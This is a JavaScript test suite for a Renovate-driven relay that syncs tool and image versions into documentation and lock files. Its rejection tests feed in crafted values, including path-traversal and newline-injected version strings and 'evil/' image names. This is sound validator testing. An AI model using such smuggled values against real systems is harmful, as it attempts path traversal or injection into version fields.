  await assert.rejects(prepare(event, 'synthetic-test-token', 'nextjs'), /Complete lockfile/);
  assert.equal(readFileSync(stateFile, 'utf8'), beforeState);
  assert.equal(existsSync(output), false);
  assert.equal(readFileSync(resolveRepoPath('utils/nextjs-dash/package.json'), 'utf8'), originalManifest);
  add(head, 'utils/nextjs-dash/package-lock.json', trusted);
  await prepare(event, 'synthetic-test-token', 'nextjs');
  assert.deepEqual(JSON.parse(readFileSync(stateFile, 'utf8')).changed, []);
  assert.match(readFileSync(output, 'utf8'), /changed=false/);
  assert.equal(npm.mock.callCount(), 2);
  assert.ok(mock.mock.calls.every(({ arguments: [, options] }) => options.method === 'GET'));
});


test('Gunicorn, Ruff and Python updates use the framework route and install the hashed lock compiler', () => {
  for (const key of ['GUNICORN_VERSION', 'RUFF_VERSION', 'PYTHON_VERSION']) {
    const proposed = env.replace(new RegExp(`^${key}:[^\\r\\n]+`, 'm'), `${key}: 99.0.0`);
    assert.deepEqual(validateVersionChange(env, proposed), [key]);
    assert.ok(pythonLockVersionKeys.includes(key));
  }
  const rule = config.packageRules.find(({ matchPackageNames, matchManagers }) =>
    matchManagers?.includes('pip_requirements') && matchPackageNames?.includes('gunicorn'));
  assert.equal(rule.enabled, false);
  assert.ok(rule.matchManagers.includes('pip-compile'));
  assert.ok(rule.matchPackageNames.includes('ruff'));
  const files = generatedFrameworkPaths();
  for (const file of [...ruffInputs, '.github/requirements/python-ci.txt', 'README.md', 'docs/tools-technologies.md']) {
    assert.ok(files.includes(file), file);
  }
  const script = readFileSync(resolveRepoPath('scripts/versions/renovate-framework-sync.mjs'), 'utf8');
  assert.ok(script.includes("route === 'pythonLock' || changed.some((key) => pythonLockVersionKeys.includes(key))"));
  const workflow = readFileSync(resolveRepoPath('.github/workflows/renovate_framework_sync.yml'), 'utf8');
  assert.match(workflow, /if: steps\.proposal\.outputs\.python_locks == 'true'/);
  assert.ok(workflow.includes('--requirement .github/requirements/lock-compiler.txt'));
});

const dockerCliDocs = ['README.md', 'docs/tools-technologies.md'];

test('Renovate routes only orchestrator Docker CLI version bumps to doc regeneration', () => {
  const rules = config.packageRules.filter((rule) => rule.addLabels?.includes('docker-cli-version'));
  assert.equal(rules.length, 1);
  assert.deepEqual(rules[0].matchManagers, ['dockerfile']);
  assert.deepEqual(rules[0].matchFileNames, [dockerCliDockerfile]);
  assert.deepEqual(rules[0].matchPackageNames, ['docker']);
  assert.deepEqual(rules[0].matchUpdateTypes, ['major', 'minor', 'patch']);
  assert.deepEqual(dockerCliDocuments().map(({ file }) => file), dockerCliDocs);
  const workflow = readFileSync(resolveRepoPath('.github/workflows/renovate_framework_sync.yml'), 'utf8');
  assert.match(workflow, /contains\(github.event.pull_request.labels.\*.name, 'docker-cli-version'\) \|\|\r?\n/);
  assert.match(workflow, /if: steps\.route\.outputs\.name == 'docker-cli'\s+id: docker_cli_docs[\s\S]*?run: node scripts\/versions\/renovate-framework-sync.mjs prepare-docker-cli/);
  assert.match(workflow, /steps.docker_cli_docs.outputs.changed == 'true' \|\|\s+steps.observability_docs.outputs.changed == 'true' \|\|\s+steps.release_tools.outputs.changed == 'true' \|\|\s+steps.web_guidance.outputs.changed == 'true'\s+env:[\s\S]*?run: node scripts\/versions\/renovate-framework-sync.mjs publish/);
});

function dockerCliFixture(t, onWrite) {
  const blobs = new Map();
  const fixture = publicationFixture(t, (route, options) => {
    if (options.method !== 'GET') return onWrite?.(route, JSON.parse(options.body)) ?? assert.fail(route);
    const content = blobs.get(route.slice('git/blobs/'.length));
    assert.ok(content, route);
    return { encoding: 'base64', content: Buffer.from(content).toString('base64') };
  });
  const { base, head, state } = fixture;
  for (const [file, entry] of base) head.set(file, entry);
  const add = (tree, file, content, mode = '100644') => {
    const sha = gitBlobSha(content);
    blobs.set(sha, content);
    tree.set(file, { type: 'blob', mode, sha });
  };
  const dockerfile = readFileSync(resolveRepoPath(dockerCliDockerfile), 'utf8');
  for (const file of [dockerCliDockerfile, ...dockerCliDocs]) {
    const content = readFileSync(resolveRepoPath(file), 'utf8');
    add(base, file, content);
    add(head, file, content);
  }
  const output = path.join(process.env.RUNNER_TEMP, 'output');
  const originalOutput = process.env.GITHUB_OUTPUT;
  process.env.GITHUB_OUTPUT = output;
  t.after(() => {
    if (originalOutput === undefined) delete process.env.GITHUB_OUTPUT;
    else process.env.GITHUB_OUTPUT = originalOutput;
  });
  const event = { number: state.number, pull_request: { base: { sha: state.baseSha } } };
  const current = readDockerCliVersion(dockerfile);
  const bump = (version = '99.1.2', digest = '0'.repeat(64)) => dockerfile
    .replace(`docker:${current}-`, `docker:${version}-`)
    .replace(/(IMAGE_DOCKER_CLI=[^@\n]+@sha256:)[a-f0-9]{64}/, (_match, prefix) => `${prefix}${digest}`);
  return { ...fixture, dockerfile, current, bump, output,
    stateFile: path.join(process.env.RUNNER_TEMP, 'renovate-framework-sync.json'),
    change: (file, content, mode) => add(head, file, content, mode),
    prepare: () => prepare(event, 'synthetic-test-token', 'dockerCli') };
}

test('Docker CLI relay renders the proposed version into every documented table and repeats as a no-op', async (t) => {
  const writes = [];
  const { change, bump, current, prepare: prepareDocs, output, stateFile, headTreeSha, state } = dockerCliFixture(t, (route, body) => {
    writes.push({ route, body });
    return { sha: String(writes.length).repeat(40) };
  });
  change(dockerCliDockerfile, bump());
  await prepareDocs();
  assert.match(readFileSync(output, 'utf8'), /^changed=true\r?\npython_locks=false/m);
  const { changed, docs } = JSON.parse(readFileSync(stateFile, 'utf8'));
  assert.deepEqual(changed, ['DOCKER_CLI_VERSION']);
  assert.deepEqual(docs.map(({ file }) => file), dockerCliDocs);
  const normalize = (content) => content.replaceAll(/ +\|/g, ' |').replaceAll(/-+\|/g, '-|');
  for (const { file, content } of docs) {
    const original = readFileSync(resolveRepoPath(file), 'utf8');
    assert.match(content, /\| Docker CLI +\| 99\.1\.2 +\|/, file);
    assert.equal(normalize(content.replaceAll('| 99.1.2 ', `| ${current} `)), normalize(original), file);
  }
  await publish('synthetic-test-token');
  assert.deepEqual(writes.map(({ route }) => route), ['git/blobs', 'git/blobs', 'git/trees', 'git/commits', 'git/refs/heads/renovate%2Fframework']);
  assert.deepEqual(writes[2].body.tree.map(({ path: file }) => file), dockerCliDocs);
  assert.equal(writes[2].body.base_tree, headTreeSha);
  assert.equal(writes[3].body.message, 'chore: relay the documented Docker CLI version');
  assert.deepEqual(writes[3].body.parents, [state.headSha]);
  assert.equal(writes[4].body.force, false);
  for (const { file, content } of docs) change(file, content);
  await prepareDocs();
  await publish('synthetic-test-token');
  assert.equal(writes.length, 5);
});

test('Docker CLI digest-only refreshes do not regenerate documentation', async (t) => {
  const { change, dockerfile, current, bump, prepare: prepareDocs, output, stateFile } = dockerCliFixture(t);
  const refreshed = bump(current, 'f'.repeat(64));
  assert.notEqual(refreshed, dockerfile);
  change(dockerCliDockerfile, refreshed);
  await prepareDocs();
  assert.match(readFileSync(output, 'utf8'), /^changed=false/m);
  assert.deepEqual(JSON.parse(readFileSync(stateFile, 'utf8')).changed, []);
});

test('Docker CLI relay rejects edits outside the image version and digest before publication', async (t) => {
  const { change, bump, base, head, prepare: prepareDocs, mock, output, stateFile } = dockerCliFixture(t);
  const bumped = bump();
  const beforeState = readFileSync(stateFile, 'utf8');
  for (const [file, content, error, mode] of [
    ['utils/orchestrator/pom.xml', 'unrelated source edit', /Unexpected file/],
    ['README.template.md', 'template edit', /Unexpected file/],
    [dockerCliDockerfile, bumped, /unchanged regular file mode/, '120000'],
    [dockerCliDockerfile, bumped.replace('ARG JAVA_RELEASE=', 'ARG JAVA_RELEASE=1'), /only the Docker CLI image version and digest/],
    [dockerCliDockerfile, bumped.replace('docker:99.1.2-cli', 'evil/docker:99.1.2-cli'), /Expected one digest-pinned stable/],
    [dockerCliDockerfile, bumped.replace('docker:99.1.2-cli', 'docker:99.1.2-rc.1-cli'), /Expected one digest-pinned stable/],
    [dockerCliDockerfile, bumped.replace('docker:99.1.2-cli', 'docker:99.1.2-dind'), /Expected one digest-pinned stable/],
    [dockerCliDockerfile, bumped.replace(/@sha256:0{64}/, ''), /Expected one digest-pinned stable/],
    [dockerCliDockerfile, `${bumped}ARG IMAGE_DOCKER_CLI=docker:1.0.0-cli@sha256:${'1'.repeat(64)}\n`, /Expected one digest-pinned stable/],
    ['README.md', 'unrelated README edit', /Refusing to overwrite/],
  ]) {
    change(dockerCliDockerfile, bumped);
    change(file, content, mode);
    await assert.rejects(prepareDocs(), error);
    for (const reset of [file, dockerCliDockerfile]) {
      if (base.has(reset)) head.set(reset, base.get(reset));
      else head.delete(reset);
    }
    assert.equal(readFileSync(stateFile, 'utf8'), beforeState);
    assert.equal(existsSync(output), false);
  }
  assert.ok(mock.mock.calls.every(({ arguments: [, options] }) => options.method === 'GET'));
});

const observabilityDocs = ['README.md', 'docs/tools-technologies.md'];

test('Renovate scans compose/obs.yml and routes observability image bumps to doc regeneration', () => {
  assert.ok(config['docker-compose'].managerFilePatterns.includes('/^compose\\/obs\\.yml$/'));
  const rules = config.packageRules.filter((rule) => rule.addLabels?.includes('observability-version'));
  assert.equal(rules.length, 1);
  assert.deepEqual(rules[0].matchManagers, ['docker-compose']);
  assert.deepEqual(rules[0].matchFileNames, [observabilityCompose]);
  assert.deepEqual(rules[0].matchPackageNames, [...observabilityPackageNames]);
  assert.deepEqual(rules[0].matchUpdateTypes, ['major', 'minor', 'patch']);
  const alloy = config.packageRules.filter((rule) => rule.matchPackageNames?.includes('grafana/alloy') && rule.allowedVersions);
  assert.deepEqual(alloy.map(({ allowedVersions }) => allowedVersions), ['<1.11.0']);
  assert.deepEqual(observabilityDocuments().map(({ file }) => file), observabilityDocs);
  const workflow = readFileSync(resolveRepoPath('.github/workflows/renovate_framework_sync.yml'), 'utf8');
  assert.match(workflow, /contains\(github.event.pull_request.labels.\*.name, 'observability-version'\) \|\|\r?\n/);
  assert.match(workflow, /if: steps\.route\.outputs\.name == 'observability'\s+id: observability_docs[\s\S]*?run: node scripts\/versions\/renovate-framework-sync.mjs prepare-observability/);
});

function observabilityFixture(t, onWrite) {
  const blobs = new Map();
  const fixture = publicationFixture(t, (route, options) => {
    if (options.method !== 'GET') return onWrite?.(route, JSON.parse(options.body)) ?? assert.fail(route);
    const content = blobs.get(route.slice('git/blobs/'.length));
    assert.ok(content, route);
    return { encoding: 'base64', content: Buffer.from(content).toString('base64') };
  });
  const { base, head, state } = fixture;
  for (const [file, entry] of base) head.set(file, entry);
  const add = (tree, file, content, mode = '100644') => {
    const sha = gitBlobSha(content);
    blobs.set(sha, content);
    tree.set(file, { type: 'blob', mode, sha });
  };
  const compose = readFileSync(resolveRepoPath(observabilityCompose), 'utf8');
  for (const file of [observabilityCompose, ...observabilityDocs]) {
    const content = readFileSync(resolveRepoPath(file), 'utf8');
    add(base, file, content);
    add(head, file, content);
  }
  const output = path.join(process.env.RUNNER_TEMP, 'output');
  const originalOutput = process.env.GITHUB_OUTPUT;
  process.env.GITHUB_OUTPUT = output;
  t.after(() => {
    if (originalOutput === undefined) delete process.env.GITHUB_OUTPUT;
    else process.env.GITHUB_OUTPUT = originalOutput;
  });
  const event = { number: state.number, pull_request: { base: { sha: state.baseSha } } };
  const current = readObservabilityVersions(compose);
  const bump = (image, version, digest = '') => {
    const start = compose.indexOf(`image: ${image}:`) + `image: ${image}:`.length;
    const end = compose.indexOf('\n', start);
    const prefix = compose[start] === 'v' ? 'v' : '';
    return `${compose.slice(0, start)}${prefix}${version}${digest}${compose.slice(compose[end - 1] === '\r' ? end - 1 : end)}`;
  };
  return { ...fixture, compose, current, bump, output,
    stateFile: path.join(process.env.RUNNER_TEMP, 'renovate-framework-sync.json'),
    change: (file, content, mode) => add(head, file, content, mode),
    prepare: () => prepare(event, 'synthetic-test-token', 'observability') };
}

test('Observability relay renders the proposed versions into every documented table and repeats as a no-op', async (t) => {
  const writes = [];
  const { change, bump, current, prepare: prepareDocs, output, stateFile } = observabilityFixture(t, (route, body) => {
    writes.push({ route, body });
    return { sha: String(writes.length).repeat(40) };
  });
  change(observabilityCompose, bump('grafana/tempo', '98.7.6'));
  await prepareDocs();
  assert.match(readFileSync(output, 'utf8'), /^changed=true\r?\npython_locks=false/m);
  const { changed, docs } = JSON.parse(readFileSync(stateFile, 'utf8'));
  assert.deepEqual(changed, ['TEMPO_VERSION']);
  assert.deepEqual(docs.map(({ file }) => file), observabilityDocs);
  const normalize = (content) => content.replaceAll(/ +\|/g, ' |').replaceAll(/-+\|/g, '-|');
  for (const { file, content } of docs) {
    const original = readFileSync(resolveRepoPath(file), 'utf8');
    assert.match(content, /\| Tempo +\| 98\.7\.6 +\|/, file);
    assert.equal(normalize(content.replaceAll('98.7.6', current.TEMPO_VERSION)), normalize(original), file);
  }
  await publish('synthetic-test-token');
  assert.deepEqual(writes.map(({ route }) => route), ['git/blobs', 'git/blobs', 'git/trees', 'git/commits', 'git/refs/heads/renovate%2Fframework']);
  assert.equal(writes[3].body.message, 'chore: relay documented observability stack versions');
  for (const { file, content } of docs) change(file, content);
  await prepareDocs();
  await publish('synthetic-test-token');
  assert.equal(writes.length, 5);
});

test('Observability relay strips the Alloy tag prefix and ignores digest-only refreshes', async (t) => {
  const { change, compose, current, bump, prepare: prepareDocs, output, stateFile } = observabilityFixture(t);
  const pinned = bump('grafana/grafana', current.GRAFANA_VERSION, `@sha256:${'f'.repeat(64)}`);
  assert.notEqual(pinned, compose);
  change(observabilityCompose, pinned);
  await prepareDocs();
  assert.match(readFileSync(output, 'utf8'), /^changed=false/m);
  assert.deepEqual(JSON.parse(readFileSync(stateFile, 'utf8')).changed, []);
  assert.match(compose, /image: grafana\/alloy:v\d/);
  assert.match(current.ALLOY_VERSION, /^\d+\.\d+\.\d+$/);
});

test('Observability relay rejects edits outside the image versions and digests before publication', async (t) => {
  const { change, bump, base, head, prepare: prepareDocs, mock, output, stateFile } = observabilityFixture(t);
  const bumped = bump('grafana/loki', '9.8.7');
  const beforeState = readFileSync(stateFile, 'utf8');
  for (const [file, content, error, mode] of [
    ['compose/docker-compose.yml', 'unrelated compose edit', /Unexpected file/],
    ['README.template.md', 'template edit', /Unexpected file/],
    [observabilityCompose, bumped, /unchanged regular file mode/, '120000'],
    [observabilityCompose, bumped.replace('container_name: loki', 'container_name: evil'), /only observability image versions and digests/],
    [observabilityCompose, bumped.replace('grafana/loki:9.8.7', 'evil/loki:9.8.7'), /Expected one stable grafana\/loki/],
    [observabilityCompose, bumped.replace('grafana/loki:9.8.7', 'grafana/loki:9.8.7-rc.1'), /Expected one stable grafana\/loki/],
    [observabilityCompose, bumped.replace('grafana/loki:9.8.7', 'grafana/loki:latest'), /Expected one stable grafana\/loki/],
    [observabilityCompose, `${bumped}  extra:\n    image: grafana/loki:1.0.0\n`, /Expected one stable grafana\/loki/],
    ['README.md', 'unrelated README edit', /Refusing to overwrite/],
  ]) {
    change(observabilityCompose, bumped);
    change(file, content, mode);
    await assert.rejects(prepareDocs(), error);
    for (const reset of [file, observabilityCompose]) {
      if (base.has(reset)) head.set(reset, base.get(reset));
      else head.delete(reset);
    }
    assert.equal(readFileSync(stateFile, 'utf8'), beforeState);
    assert.equal(existsSync(output), false);
  }
  assert.ok(mock.mock.calls.every(({ arguments: [, options] }) => options.method === 'GET'));
});

const otelAgentPackage = 'open-telemetry/opentelemetry-java-instrumentation';
const yqPackage = 'mikefarah/yq';

// Literal forms of the patterns in the release downloads' replacement templates; an unlisted pattern fails the test.
const downloadPatterns = {
  '^v': /^v/g,
  '[a-f0-9]{64}$': /[a-f0-9]{64}$/g,
  'OTEL_JAVA_AGENT_VERSION=[0-9.]+': /OTEL_JAVA_AGENT_VERSION=[0-9.]+/g,
  'YQ_VERSION=[0-9.]+': /YQ_VERSION=[0-9.]+/g,
};

// Evaluates Renovate's nested `replace find with context` helper calls, innermost first.
function renderDownloadReplacement(template, values) {
  const call = /\(?replace '([^']*)' ('[^']*'|\w+) (\w+)\)?/;
  const scope = { ...values };
  let expression = template.replace(/^\{\{\{|\}\}\}$/g, '');
  for (let step = 0; call.test(expression); step += 1) {
    expression = expression.replace(call, (_, find, replacement, context) => {
      assert.ok(Object.hasOwn(downloadPatterns, find), `Unlisted template pattern: ${find}`);
      const value = replacement.startsWith("'") ? replacement.slice(1, -1) : scope[replacement];
      scope[`step${step}`] = scope[context].replace(downloadPatterns[find], value);
      return `step${step}`;
    });
  }
  return scope[expression];
}

// Instrumentation calls the SDK's unstable incubator API, so a lone SDK bump can fail at runtime (PR #734).
test('Renovate updates the OpenTelemetry Java SDK, instrumentation and agent in one PR', () => {
  const packages = ['io.opentelemetry:opentelemetry-bom', 'io.opentelemetry.instrumentation:opentelemetry-instrumentation-bom', otelAgentPackage];
  const rules = config.packageRules.filter(({ matchPackageNames, groupName }) => groupName && packages.some((name) => matchPackageNames?.includes(name)));
  assert.equal(rules.length, 1);
  const { description, prBodyNotes, ...rule } = rules[0];
  assert.ok(description);
  assert.match(prBodyNotes.join(' '), /otelSdkVersion/);
  // Exact match: any further matcher would let one update leave the group.
  assert.deepEqual(rule, { matchManagers: ['maven', 'custom.regex'], matchPackageNames: packages, groupName: 'OpenTelemetry Java' });
});

// The value of an active ARG line.
function pinned(source, name) {
  const line = source.split('\n').find((text) => text.startsWith(`ARG ${name}=`));
  assert.ok(line, name);
  return line.slice(`ARG ${name}=`.length);
}

for (const { name, packageName, arg, group, minimumFiles } of [
  { name: 'Java agent', packageName: otelAgentPackage, arg: 'OTEL_JAVA_AGENT', group: 'agentVersion', minimumFiles: 6 },
  { name: 'yq', packageName: yqPackage, arg: 'YQ', group: 'yqVersion', minimumFiles: 1 },
]) test(`Renovate updates every ${name} version together with its SHA-256`, () => {
  const managers = config.customManagers.filter(({ depNameTemplate }) => depNameTemplate === packageName);
  assert.equal(managers.length, 1);
  const [manager] = managers;
  // This datasource resolves the asset digest, but only for exact tags such as v2.34.0.
  assert.equal(manager.datasourceTemplate, 'github-release-attachments');
  assert.equal(manager.currentValueTemplate, `v{{{${group}}}}`);
  assert.equal(manager.managerFilePatterns.length, 1);
  const filePattern = new RegExp(manager.managerFilePatterns[0].slice(1, -1));
  const listing = childProcess.spawnSync('git', ['grep', '-lE', `^ARG ${arg}_VERSION=`, '--', '*Dockerfile*'], { cwd: resolveRepoPath('.'), encoding: 'utf8' });
  assert.equal(listing.status, 0);
  const files = listing.stdout.trim().split('\n');
  assert.ok(files.length >= minimumFiles, `Expected every Dockerfile that downloads ${name}`);
  const digest = 'ab'.repeat(32);
  for (const file of files) {
    assert.match(file, filePattern);
    const source = readFileSync(resolveRepoPath(file), 'utf8').replaceAll('\r\n', '\n');
    const expected = source
      .replace(`ARG ${arg}_VERSION=${pinned(source, `${arg}_VERSION`)}`, `ARG ${arg}_VERSION=99.0.1`)
      .replace(`ARG ${arg}_SHA256=${pinned(source, `${arg}_SHA256`)}`, `ARG ${arg}_SHA256=${digest}`);
    for (const eol of ['\n', '\r\n']) {
      const content = source.replaceAll('\n', eol);
      const matches = [...content.matchAll(new RegExp(manager.matchStrings[0], 'g'))];
      assert.equal(matches.length, 1, file);
      const [{ 0: replaceString, groups }] = matches;
      assert.ok(content.includes(`ARG ${arg}_VERSION=${groups[group]}${eol}`), file);
      assert.ok(content.includes(`ARG ${arg}_SHA256=${groups.currentDigest}${eol}`), file);
      const updated = renderDownloadReplacement(manager.autoReplaceStringTemplate, { replaceString, newValue: 'v99.0.1', newDigest: digest });
      assert.equal(content.replace(replaceString, () => updated), expected.replaceAll('\n', eol), file);
      const disabled = content.replace(`ARG ${arg}_VERSION=`, `# ARG ${arg}_VERSION=`);
      assert.doesNotMatch(disabled, new RegExp(manager.matchStrings[0]));
    }
  }
});

const pmdDocs = ['README.md', 'docs/LINTING_AND_CODE_QUALITY.md'];

test('Renovate routes only orchestrator PMD engine bumps to the lock and doc relay', () => {
  const rules = config.packageRules.filter((rule) => rule.addLabels?.includes('pmd-version'));
  assert.equal(rules.length, 1);
  assert.deepEqual(rules[0].matchManagers, ['maven']);
  assert.deepEqual(rules[0].matchFileNames, [pmdPom]);
  assert.deepEqual(rules[0].matchPackageNames, ['net.sourceforge.pmd:pmd-core', 'net.sourceforge.pmd:pmd-java']);
  assert.deepEqual(rules[0].matchUpdateTypes, ['major', 'minor', 'patch']);
  assert.equal(rules[0].groupName, 'PMD');
  assert.deepEqual(pmdDocuments().map(({ file }) => file), pmdDocs);
  const workflow = readFileSync(resolveRepoPath('.github/workflows/renovate_framework_sync.yml'), 'utf8');
  assert.match(workflow, /contains\(github.event.pull_request.labels.\*.name, 'pmd-version'\) \|\|\r?\n/);
  assert.match(workflow, /if: steps\.route\.outputs\.name == 'pmd'\s+id: pmd\s[\s\S]*?run: node scripts\/versions\/renovate-framework-sync.mjs prepare-pmd/);
  assert.match(workflow, /if: steps\.route\.outputs\.name == 'python-lock'\s+id: python_lock\s/);
  assert.match(workflow, /steps.pmd.outputs.changed == 'true' \|\|\s+steps.docker_cli_docs.outputs.changed == 'true' \|\|\s+steps.observability_docs.outputs.changed == 'true' \|\|\s+steps.release_tools.outputs.changed == 'true' \|\|\s+steps.web_guidance.outputs.changed == 'true'\s+env:[\s\S]*?run: node scripts\/versions\/renovate-framework-sync.mjs publish/);
});

function pmdFixture(t, { onWrite, onPublicRequest } = {}) {
  const blobs = new Map();
  const fixture = publicationFixture(t, (route, options) => {
    if (options.method !== 'GET') return onWrite?.(route, JSON.parse(options.body)) ?? assert.fail(route);
    const content = blobs.get(route.slice('git/blobs/'.length));
    assert.ok(content, route);
    return { encoding: 'base64', content: Buffer.from(content).toString('base64') };
  }, onPublicRequest);
  const { base, head, state } = fixture;
  for (const [file, entry] of base) head.set(file, entry);
  const add = (tree, file, content, mode = '100644') => {
    const sha = gitBlobSha(content);
    blobs.set(sha, content);
    tree.set(file, { type: 'blob', mode, sha });
  };
  const pom = readFileSync(resolveRepoPath(pmdPom), 'utf8');
  for (const file of [pmdPom, pmdLock, ...pmdDocs]) {
    const content = readFileSync(resolveRepoPath(file), 'utf8');
    add(base, file, content);
    add(head, file, content);
  }
  const output = path.join(process.env.RUNNER_TEMP, 'output');
  const originalOutput = process.env.GITHUB_OUTPUT;
  process.env.GITHUB_OUTPUT = output;
  t.after(() => {
    if (originalOutput === undefined) delete process.env.GITHUB_OUTPUT;
    else process.env.GITHUB_OUTPUT = originalOutput;
  });
  const event = { number: state.number, pull_request: { base: { sha: state.baseSha } } };
  const current = readPmdVersion(pom);
  const bump = (version = '99.1.2') => pom.replace(`<pmd.version>${current}</pmd.version>`, `<pmd.version>${version}</pmd.version>`);
  return { ...fixture, pom, current, bump, output,
    stateFile: path.join(process.env.RUNNER_TEMP, 'renovate-framework-sync.json'),
    change: (file, content, mode) => add(head, file, content, mode),
    prepare: () => prepare(event, 'synthetic-test-token', 'pmd') };
}

const pmdDigest = '9'.repeat(64);
const pmdRelease = (url) => {
  assert.equal(url, 'https://api.github.com/repos/pmd/pmd/releases/tags/pmd_releases%2F99.1.2');
  return { tag_name: 'pmd_releases/99.1.2', assets: [{ name: 'pmd-dist-99.1.2-bin.zip', digest: `sha256:${pmdDigest}` }] };
};

test('PMD relay pins the upstream digest, renders the docs and repeats as a no-op', async (t) => {
  const writes = [];
  const publicRequests = [];
  const { change, bump, current, prepare: preparePmdRelay, output, stateFile, headTreeSha, state } = pmdFixture(t, {
    onWrite: (route, body) => {
      writes.push({ route, body });
      return { sha: String(writes.length).repeat(40) };
    },
    onPublicRequest: (url, options) => {
      publicRequests.push({ url, options });
      return pmdRelease(url);
    },
  });
  change(pmdPom, bump());
  await preparePmdRelay();
  assert.equal(publicRequests.length, 1);
  assert.equal(publicRequests[0].options.method, 'GET');
  assert.match(readFileSync(output, 'utf8'), /^changed=true\r?\npython_locks=false/m);
  const { changed, files } = JSON.parse(readFileSync(stateFile, 'utf8'));
  assert.deepEqual(changed, ['PMD_VERSION']);
  assert.deepEqual(files.map(({ file }) => file), [pmdLock, ...pmdDocs]);
  assert.equal(files[0].content, formatPmdLock('99.1.2', pmdDigest));
  for (const { file, content } of files.slice(1)) {
    const original = readFileSync(resolveRepoPath(file), 'utf8');
    assert.ok(content.includes('PMD 99.1.2'), file);
    assert.equal(content.replaceAll('PMD 99.1.2', `PMD ${current}`), original, file);
  }
  await publish('synthetic-test-token');
  assert.deepEqual(writes.map(({ route }) => route), ['git/blobs', 'git/blobs', 'git/blobs', 'git/trees', 'git/commits', 'git/refs/heads/renovate%2Fframework']);
  assert.deepEqual(writes[3].body.tree.map(({ path: file }) => file), [pmdLock, ...pmdDocs]);
  assert.ok(writes[3].body.tree.every(({ path: file }) => !file.startsWith('.github/workflows/')), 'No workflow-file permission is needed');
  assert.equal(writes[3].body.base_tree, headTreeSha);
  assert.equal(writes[4].body.message, 'chore: relay the PMD version to its CI lock and docs');
  assert.deepEqual(writes[4].body.parents, [state.headSha]);
  assert.equal(writes[5].body.force, false);
  for (const { file, content } of files) change(file, content);
  await preparePmdRelay();
  await publish('synthetic-test-token');
  assert.equal(writes.length, 6);
});

test('PMD relay rejects other edits and invalid versions before any upstream lookup', async (t) => {
  let lookups = 0;
  const { change, bump, base, head, prepare: preparePmdRelay, mock, output, stateFile } = pmdFixture(t, {
    onPublicRequest: (url) => {
      lookups += 1;
      return pmdRelease(url);
    },
  });
  const bumped = bump();
  const beforeState = readFileSync(stateFile, 'utf8');
  for (const [file, content, error, mode] of [
    ['utils/orchestrator/Dockerfile', 'unrelated source edit', /Unexpected file/],
    ['.github/workflows/pmd.yml', 'workflow edit', /Unexpected file/],
    ['README.template.md', 'template edit', /Unexpected file/],
    [pmdPom, bumped, /unchanged regular file mode/, '120000'],
    [pmdPom, bumped.replace(/<maven-pmd-plugin\.version>[^<]+</, '<maven-pmd-plugin.version>9.9.9<'), /only the <pmd\.version> property/],
    [pmdPom, bump('99.1.2-rc1'), /stable X\.Y\.Z/],
    [pmdPom, bump('99.1.2/../../evil'), /stable X\.Y\.Z/],
    [pmdPom, bump('99.1.2%2F..'), /stable X\.Y\.Z/],
    [pmdPom, bump('99.1.2\n'), /stable X\.Y\.Z/],
    [pmdPom, `${bumped}<pmd.version>99.1.2</pmd.version>`, /Expected one <pmd\.version>/],
  ]) {
    change(pmdPom, bumped);
    change(file, content, mode);
    await assert.rejects(preparePmdRelay(), error);
    for (const reset of [file, pmdPom]) {
      if (base.has(reset)) head.set(reset, base.get(reset));
      else head.delete(reset);
    }
    assert.equal(readFileSync(stateFile, 'utf8'), beforeState);
    assert.equal(existsSync(output), false);
  }
  assert.equal(lookups, 0, 'Rejected proposals never reach the upstream release API');
  // Existing PR edits to generated files are refused after the lookup, before any write.
  for (const file of [pmdLock, 'README.md']) {
    change(pmdPom, bumped);
    change(file, `unrelated edit to ${file}`);
    await assert.rejects(preparePmdRelay(), /Refusing to overwrite/);
    head.set(file, base.get(file));
    head.set(pmdPom, base.get(pmdPom));
  }
  assert.equal(lookups, 2);
  assert.ok(mock.mock.calls.every(({ arguments: [, options] }) => options.method === 'GET'));
});

const apmLockFile = 'apm.lock.yaml';
const webGuidanceGenerated = [...webGuidanceDeployments, apmLockFile];

test('Renovate routes only Modern Web Guidance pin bumps to the deployed-copy relay', () => {
  const rules = config.packageRules.filter((rule) => rule.addLabels?.includes('web-guidance-version'));
  assert.equal(rules.length, 1);
  assert.deepEqual(rules[0].matchManagers, ['custom.regex']);
  assert.deepEqual(rules[0].matchFileNames, [webGuidanceSkill]);
  assert.deepEqual(rules[0].matchPackageNames, ['modern-web-guidance']);
  // The relay diffs the PR against its base, so the branch must not fall behind main.
  assert.equal(rules[0].rebaseWhen, 'behind-base-branch');
  assert.equal(rules[0].automerge, false);
  const workflow = readFileSync(resolveRepoPath('.github/workflows/renovate_framework_sync.yml'), 'utf8');
  assert.match(workflow, /contains\(github.event.pull_request.labels.\*.name, 'web-guidance-version'\)\)\r?\n/);
  assert.match(workflow, /if: steps\.route\.outputs\.name == 'web-guidance'\s+id: web_guidance\s[\s\S]*?run: node scripts\/versions\/renovate-framework-sync.mjs prepare-web-guidance/);
  assert.match(workflow, /steps\.web_guidance\.outputs\.changed == 'true'\s+env:[\s\S]*?run: node scripts\/versions\/renovate-framework-sync.mjs publish/);
  const step = workflow.replaceAll('\r\n', '\n').split('id: web_guidance\n')[1].split('\n      - name: ')[0];
  assert.doesNotMatch(step, /apm|python|secrets\./, 'The privileged route runs no APM CLI and holds no write token');
});

// The relay accepts only the version change, so any guidance that mentions the upstream
// link or the APM upgrade for this skill must send that work to a separate follow-up PR.
const webGuidanceManualStep = /upgrade[- ]apm|upgrade script|skill link|update its link|upstream skill (?:reference|revision|commit)/i;

test('web guidance docs and the Renovate note keep the link update out of the relayed PR', () => {
  const [rule] = config.packageRules.filter((entry) => entry.addLabels?.includes('web-guidance-version'));
  const kit = readFileSync(resolveRepoPath('docs/AGENT_KIT.md'), 'utf8').split(/\r?\n/)
    .filter((line) => /Modern Web Guidance|dashboard-web-guidance/.test(line));
  const guidance = [rule.description, ...rule.prBodyNotes, ...kit].filter((text) => webGuidanceManualStep.test(text));
  // Guard against a vacuous pass if the guidance is renamed or moved.
  assert.ok(guidance.length >= 3, 'Expected the Renovate note and AGENT_KIT.md to describe the manual link step');
  for (const text of guidance) assert.match(text, /follow-up PR/, text);
});

function webGuidanceFixture(t, { onWrite } = {}) {
  const blobs = new Map();
  const fixture = publicationFixture(t, (route, options) => {
    if (options.method !== 'GET') return onWrite?.(route, JSON.parse(options.body)) ?? assert.fail(route);
    const content = blobs.get(route.slice('git/blobs/'.length));
    assert.ok(content, route);
    return { encoding: 'base64', content: Buffer.from(content).toString('base64') };
  });
  const { base, head, state } = fixture;
  for (const [file, entry] of base) head.set(file, entry);
